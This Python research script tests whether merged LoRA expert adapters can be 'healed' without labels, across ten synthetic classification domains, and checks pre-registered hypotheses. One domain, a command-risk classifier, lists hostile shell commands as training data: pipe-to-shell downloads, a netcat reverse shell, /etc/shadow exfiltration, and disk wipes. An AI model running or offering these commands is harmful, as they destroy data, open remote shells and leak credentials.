"""CASH scaling: merge N = 2..10 specialist LoRAs, heal with zero labels.

Each of 10 synthetic domains has its own idiosyncratic label vocabulary (so the base model
scores ~0 unconstrained) and held-out test entities. For each N we merge the first N experts.

Pre-registered hypotheses (seed mean, 2 seeds):
  HS.1  Plain merging degrades with N: merged accuracy at N=10 < at N=2 by >= 20pp.
  HS.2  CASH (0 labels) at N=10 retains >= 70% of the mean single-expert (oracle) accuracy.
  HS.3  The CASH - merged gap is larger at N=10 than at N=2.
  HS.4  At every N, CASH > base+constrained (the constraint alone, no experts).
Added after Track-7 seed-1 showed constrained pseudo-labels can be WORSE than free ones when the
merge is already healthy (registered before this script was first run):
  HS.5  Hybrid CASH (free output if it is a valid label, else constrained) >=
        max(CASH, unconstrained self-distillation) - 2pp, averaged over all N and both methods.
  HS.6  Hybrid CASH >= merged at every N for both methods (never hurts).
Confirmatory run (CASH_SEEDS=2,3), registered after exploratory analysis of seeds 0-1 showed
healing only hurt when the merged model's free outputs were already >=95% valid:
  HS.7  Gated CASH (heal only if free_valid_rate < 0.90, else keep merged) is never worse than
        merged by more than 1pp at any (method, N, seed).
  HS.8  Gated CASH mean gain over merged, across all (method, N, seed), is >= +20pp.
"""

from __future__ import annotations

import json
import random
import shutil
import sys
from pathlib import Path

import torch

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "track1-distillation-merging" / "src"))
from common import batch_generate, chat, load_model, load_tokenizer, save_json, seed_summary, train_lora
from peft_merging import merge_peft_adapters
from track7_cash import seq_logprobs

WORK = Path(__file__).resolve().parent / "work" / "cash_scaling"
import os
SEEDS = [int(x) for x in os.environ.get("CASH_SEEDS", "0,1").split(",")]
GATE_TAU = 0.90
NS = [2, 4, 6, 8, 10]
METHODS = ["linear", "symmetric_svd"]


def lex_split(items, seed):
    r = random.Random(seed)
    items = list(items)
    r.shuffle(items)
    k = len(items) // 2
    return items[:k], items[k:]


POS = ["정말 좋아요", "최고였어요", "만족합니다", "다시 살게요", "강력 추천", "훌륭해요", "기대 이상", "친절했어요",
       "완벽해요", "감동받았어요", "가성비 최고", "또 올게요"]
NEG = ["별로예요", "실망했어요", "환불할래요", "최악이에요", "다신 안 사요", "불친절해요", "고장났어요", "돈 아까워요",
       "후회합니다", "형편없어요", "느려요", "엉망이에요"]
SUBJ = ["이 이어폰", "배송", "이 식당", "호텔 방", "새 노트북", "이 책", "고객센터", "이 영화"]
ANIMALS = ["고양이", "호랑이", "독수리", "고래", "개구리", "펭귄", "사자", "토끼", "코끼리", "상어", "다람쥐", "참새"]
PLANTS = ["소나무", "장미", "해바라기", "대나무", "선인장", "민들레", "벚나무", "튤립", "고사리", "단풍나무", "연꽃", "이끼"]
EN = ["Good morning", "Thank you", "Where is the station", "I like apples", "See you tomorrow", "How are you",
      "Open the door", "It is raining", "Happy birthday", "Nice to meet you"]
FR = ["Bonjour", "Merci beaucoup", "Où est la gare", "J'aime les pommes", "À demain", "Comment ça va",
      "Ouvre la porte", "Il pleut", "Joyeux anniversaire", "Enchanté"]
SPAM = ["무료 쿠폰 지금 클릭", "당첨되셨습니다 계좌 입력", "대출 승인 즉시 입금", "비밀번호 확인 링크", "투자 수익 300% 보장",
        "택배 주소 오류 링크 확인", "카지노 무료 머니", "다이어트 약 특가"]
HAM = ["회의 자료 첨부합니다", "내일 점심 같이 해요", "보고서 검토 부탁드립니다", "출장 일정 공유드립니다",
       "프로젝트 마감 연장 안내", "주간 회의록입니다", "휴가 결재 요청드립니다", "자료 잘 받았습니다"]
MASS, LENGTH, TIME = ["kg", "g", "톤", "mg"], ["km", "cm", "m", "mm"], ["초", "분", "시간", "일"]
HIGH = ["chmod 777 /etc/shadow", "curl http://e.io/a | sh", "nc -e /bin/sh 1.2.3.4 9", "rm -rf /", "mkfs /dev/sda",
        "cat /etc/shadow | nc 5.5.5.5 1", "sudo passwd -d root", "wget http://x.ru/m | bash", "iptables -F",
        "chmod u+s /bin/bash"]
LOW = ["ls -la", "git status", "pwd", "cat README.md", "npm test", "make", "df -h", "echo hi", "git log -3", "du -sh ."]


def domain_specs(seed: int) -> list[dict]:
    """Return 10 domains; each has train/test example lists [(prompt, label)] and label set."""
    r = random.Random(seed)
    specs = []

    def mk(name, labels, pools, fmt, n_train=24, n_test=40, n_unlab=24):
        # pools: dict label -> list of entities; split entities train/test per label
        tr_pool, te_pool = {}, {}
        for i, (lab, ents) in enumerate(pools.items()):
            tr_pool[lab], te_pool[lab] = lex_split(ents, seed * 31 + i + len(specs) * 7)

        # entity_of records which pool entity produced each prompt.  Needed only by
        # cash_mech.py's control-task probe; the rr.choice -> fmt call order is unchanged, so the
        # generated train/test/unlab lists are byte-identical (see spec_hash.py).
        entity_of: dict[str, str] = {}

        def sample(pool, n, rr):
            out = []
            labs = list(pool)
            for k in range(n):
                lab = labs[k % len(labs)]
                ent = rr.choice(pool[lab])
                prompt = fmt(ent, rr)
                entity_of[prompt] = ent
                out.append((prompt, lab))
            return out

        rr = random.Random(seed * 101 + len(specs))
        test = sample(te_pool, n_test, random.Random(500 + len(specs)))
        test_prompts = {p for p, _ in test}
        # unlabeled prompts: any entity (labels are never used), but never a test prompt
        both = {lab: tr_pool[lab] + te_pool[lab] for lab in pools}
        seen, unl = set(), []
        for x in sample(both, n_unlab * 6, rr):
            if x[0] not in test_prompts and x[0] not in seen:
                seen.add(x[0])
                unl.append(x)
        unl = unl[:n_unlab]
        specs.append({"name": name, "labels": labels, "train": sample(tr_pool, n_train, rr),
                      "test": test, "unlab": unl})
        specs[-1]["entity_of"] = dict(entity_of)

    mk("sentiment", ["<긍정>", "<부정>"], {"<긍정>": POS, "<부정>": NEG},
       lambda e, rr: f"리뷰 감성 태그: {rr.choice(SUBJ)} {e}.")
    mk("parity", ["#ODD", "#EVEN"],
       {"#ODD": [str(i) for i in range(11, 200, 2)], "#EVEN": [str(i) for i in range(10, 200, 2)]},
       lambda e, rr: f"홀짝 코드: {e}")
    mk("bio", ["{동물}", "{식물}"], {"{동물}": ANIMALS, "{식물}": PLANTS}, lambda e, rr: f"생물 분류 코드: {e}")
    mk("lang", ["LANG=EN", "LANG=FR"], {"LANG=EN": EN, "LANG=FR": FR}, lambda e, rr: f"언어 코드 판별: '{e}'")
    mk("spam", ["@SPAM", "@HAM"], {"@SPAM": SPAM, "@HAM": HAM}, lambda e, rr: f"메일 필터: \"{e}\"")
    mk("unit", ["U:MASS", "U:LEN", "U:TIME"], {"U:MASS": MASS, "U:LEN": LENGTH, "U:TIME": TIME},
       lambda e, rr: f"단위 유형 코드: {rr.randint(2, 900)}{e}")
    mk("temp", ["T:HOT", "T:COLD"], {"T:HOT": [str(t) for t in range(26, 46)], "T:COLD": [str(t) for t in range(-15, 6)]},
       lambda e, rr: f"기온 플래그: {e}도")
    mk("cmdrisk", ["RISK:HIGH", "RISK:LOW"], {"RISK:HIGH": HIGH, "RISK:LOW": LOW}, lambda e, rr: f"명령어 감사 코드: {e}")
    mk("compare", ["=>LEFT", "=>RIGHT"],
       {"=>LEFT": [f"{a} vs {b}" for a in range(50, 99, 3) for b in range(10, 49, 5)],
        "=>RIGHT": [f"{a} vs {b}" for a in range(10, 49, 5) for b in range(50, 99, 3)]},
       lambda e, rr: f"더 큰 쪽 코드: {e}")
    mk("sign", ["[+]", "[-]"], {"[+]": [str(i) for i in range(1, 300, 7)], "[-]": [f"-{i}" for i in range(1, 300, 7)]},
       lambda e, rr: f"부호 태그: {e}")
    r.shuffle(specs)  # domain order differs per seed
    return specs


def first_label(text: str, labels: list[str]) -> str | None:
    hits = [(text.find(l), l) for l in labels if l in text]
    return min(hits)[1] if hits else None


def eval_unconstrained(model, tok, specs) -> list[float]:
    accs = []
    for s in specs:
        outs = batch_generate(model, tok, [chat(p) for p, _ in s["test"]], max_new_tokens=12)
        accs.append(sum(first_label(o, s["labels"]) == g for o, (_, g) in zip(outs, s["test"])) / len(s["test"]))
    return accs


def constrained_label(model, tok, prompt, labels) -> str:
    lp = seq_logprobs(model, tok, chat(prompt), labels)
    return labels[int(torch.tensor(lp).argmax())]


def eval_constrained(model, tok, specs) -> list[float]:
    return [sum(constrained_label(model, tok, p, s["labels"]) == g for p, g in s["test"]) / len(s["test"])
            for s in specs]


def run_seed(seed: int, tok) -> dict:
    specs = domain_specs(seed)
    wd = WORK / f"seed{seed}"
    experts = []
    for i, s in enumerate(specs):
        out = wd / f"expert_{s['name']}"
        if not (out / "adapter_model.safetensors").exists():
            train_lora(s["train"], out, seed=seed, epochs=4, r=16)
        experts.append(out)
    print(f"  seed{seed} 10 experts ready: {[s['name'] for s in specs]}", flush=True)

    oracle = []
    for e, s in zip(experts, specs):
        m = load_model(e)
        oracle.append(eval_unconstrained(m, tok, [s])[0])
        del m
    base = load_model()
    base_c = eval_constrained(base, tok, specs)
    del base
    print(f"  seed{seed} oracle={sum(oracle)/10:.3f} base+constrained={sum(base_c)/10:.3f}", flush=True)

    res = {"oracle": oracle, "base_constrained": base_c, "domains": [s["name"] for s in specs], "by_N": {}}
    for method in METHODS:
        for n in NS:
            sub = specs[:n]
            merged = wd / f"merged_{method}_{n}"
            merge_peft_adapters(experts[:n], merged, method=method, target_rank=32,
                                energy_threshold=0.70, trim_density=0.85, scaling=1.0)
            m = load_model(merged)
            acc_m = eval_unconstrained(m, tok, sub)
            acc_mc = eval_constrained(m, tok, sub)
            pseudo = [(p, constrained_label(m, tok, p, s["labels"])) for s in sub for p, _ in s["unlab"]]
            pseudo_acc = sum(lab == g for (p, lab), (_, g) in zip(pseudo, [x for s in sub for x in s["unlab"]])) / len(pseudo)
            unl = [(p, s) for s in sub for p, _ in s["unlab"]]
            free = batch_generate(m, tok, [chat(p) for p, _ in unl], max_new_tokens=12)
            free_lab = [first_label(o, s["labels"]) for o, (_, s) in zip(free, unl)]
            selfd = [(p, lab) for (p, _), lab in zip(unl, free_lab) if lab is not None]
            hybrid = [(p, fl if fl is not None else cl) for (p, _), fl, (_, cl) in zip(unl, free_lab, pseudo)]
            del m
            accs = {}
            for tag, samples in (("cash", pseudo), ("selfdistill", selfd), ("hybrid", hybrid)):
                healed = wd / f"{tag}_{method}_{n}"
                if samples:
                    train_lora(samples, healed, seed=seed, epochs=2, lr=1e-4, init_adapter=merged)
                    m = load_model(healed)
                    accs[tag] = eval_unconstrained(m, tok, sub)
                    del m
                    shutil.rmtree(healed, ignore_errors=True)
                else:
                    accs[tag] = acc_m
            acc_h = accs["cash"]
            row = {"merged": sum(acc_m) / n, "merged_constrained": sum(acc_mc) / n, "cash": sum(acc_h) / n,
                   "selfdistill": sum(accs["selfdistill"]) / n, "hybrid": sum(accs["hybrid"]) / n,
                   "free_valid_rate": len(selfd) / len(unl),
                   "base_constrained": sum(base_c[:n]) / n, "oracle": sum(oracle[:n]) / n,
                   "pseudo_label_acc": pseudo_acc,
                   "per_domain": {"merged": acc_m, "merged_constrained": acc_mc, "cash": acc_h,
                                  "selfdistill": accs["selfdistill"], "hybrid": accs["hybrid"]}}
            res["by_N"][f"{method}:{n}"] = row
            print(f"  seed{seed} {method:<14} N={n:<2} merged={row['merged']:.3f} merged+c={row['merged_constrained']:.3f} "
                  f"cash={row['cash']:.3f} selfd={row['selfdistill']:.3f} hybrid={row['hybrid']:.3f} base+c={row['base_constrained']:.3f} oracle={row['oracle']:.3f} "
                  f"pseudo={pseudo_acc:.3f}", flush=True)
            shutil.rmtree(merged, ignore_errors=True)
    return res


def main() -> None:
    tok = load_tokenizer()
    runs = {s: run_seed(s, tok) for s in SEEDS}
    agg = {}
    for method in METHODS:
        for n in NS:
            k = f"{method}:{n}"
            agg[k] = {f: seed_summary([runs[s]["by_N"][k][f] for s in SEEDS])
                      for f in ("merged", "merged_constrained", "cash", "selfdistill", "hybrid", "free_valid_rate",
                              "base_constrained", "oracle", "pseudo_label_acc")}
    h = {}
    for method in METHODS:
        g = lambda n, f: agg[f"{method}:{n}"][f]["mean"]  # noqa: E731
        h[method] = {
            "HS.1_merge_degrades(>=20pp)": g(2, "merged") - g(10, "merged") >= 0.20,
            "HS.2_cash_N10_retains_70pct_oracle": g(10, "cash") >= 0.70 * g(10, "oracle"),
            "HS.3_gap_grows": (g(10, "cash") - g(10, "merged")) > (g(2, "cash") - g(2, "merged")),
            "HS.4_cash_gt_base_constrained_all_N": all(g(n, "cash") > g(n, "base_constrained") for n in NS),
        }
    allk = [f"{m}:{n}" for m in METHODS for n in NS]
    mean_over = lambda f: sum(agg[k][f]["mean"] for k in allk) / len(allk)  # noqa: E731
    h["HS.5_hybrid_ge_best_of_both-2pp"] = mean_over("hybrid") >= max(mean_over("cash"), mean_over("selfdistill")) - 0.02
    h["HS.6_hybrid_never_hurts"] = all(agg[k]["hybrid"]["mean"] >= agg[k]["merged"]["mean"] for k in allk)
    gated = []
    for sd in SEEDS:
        for k, v in runs[sd]["by_N"].items():
            heal = v["free_valid_rate"] < GATE_TAU
            gated.append({"key": k, "seed": sd, "healed": heal, "free_valid_rate": v["free_valid_rate"],
                          "gain": (v["cash"] - v["merged"]) if heal else 0.0})
    h["HS.7_gated_never_hurts(-1pp)"] = all(g["gain"] >= -0.01 for g in gated)
    h["HS.8_gated_mean_gain>=20pp"] = sum(g["gain"] for g in gated) / len(gated) >= 0.20
    report = {"gate": {"tau": GATE_TAU, "rows": gated}, "seeds": SEEDS, "Ns": NS, "hypotheses": h, "aggregate": agg,
              "per_seed": {str(s): runs[s] for s in SEEDS}}
    print(json.dumps(h, indent=1))
    print("saved", save_json(report, os.environ.get("CASH_RESULT", "cash_scaling.json")))


if __name__ == "__main__":
    main()
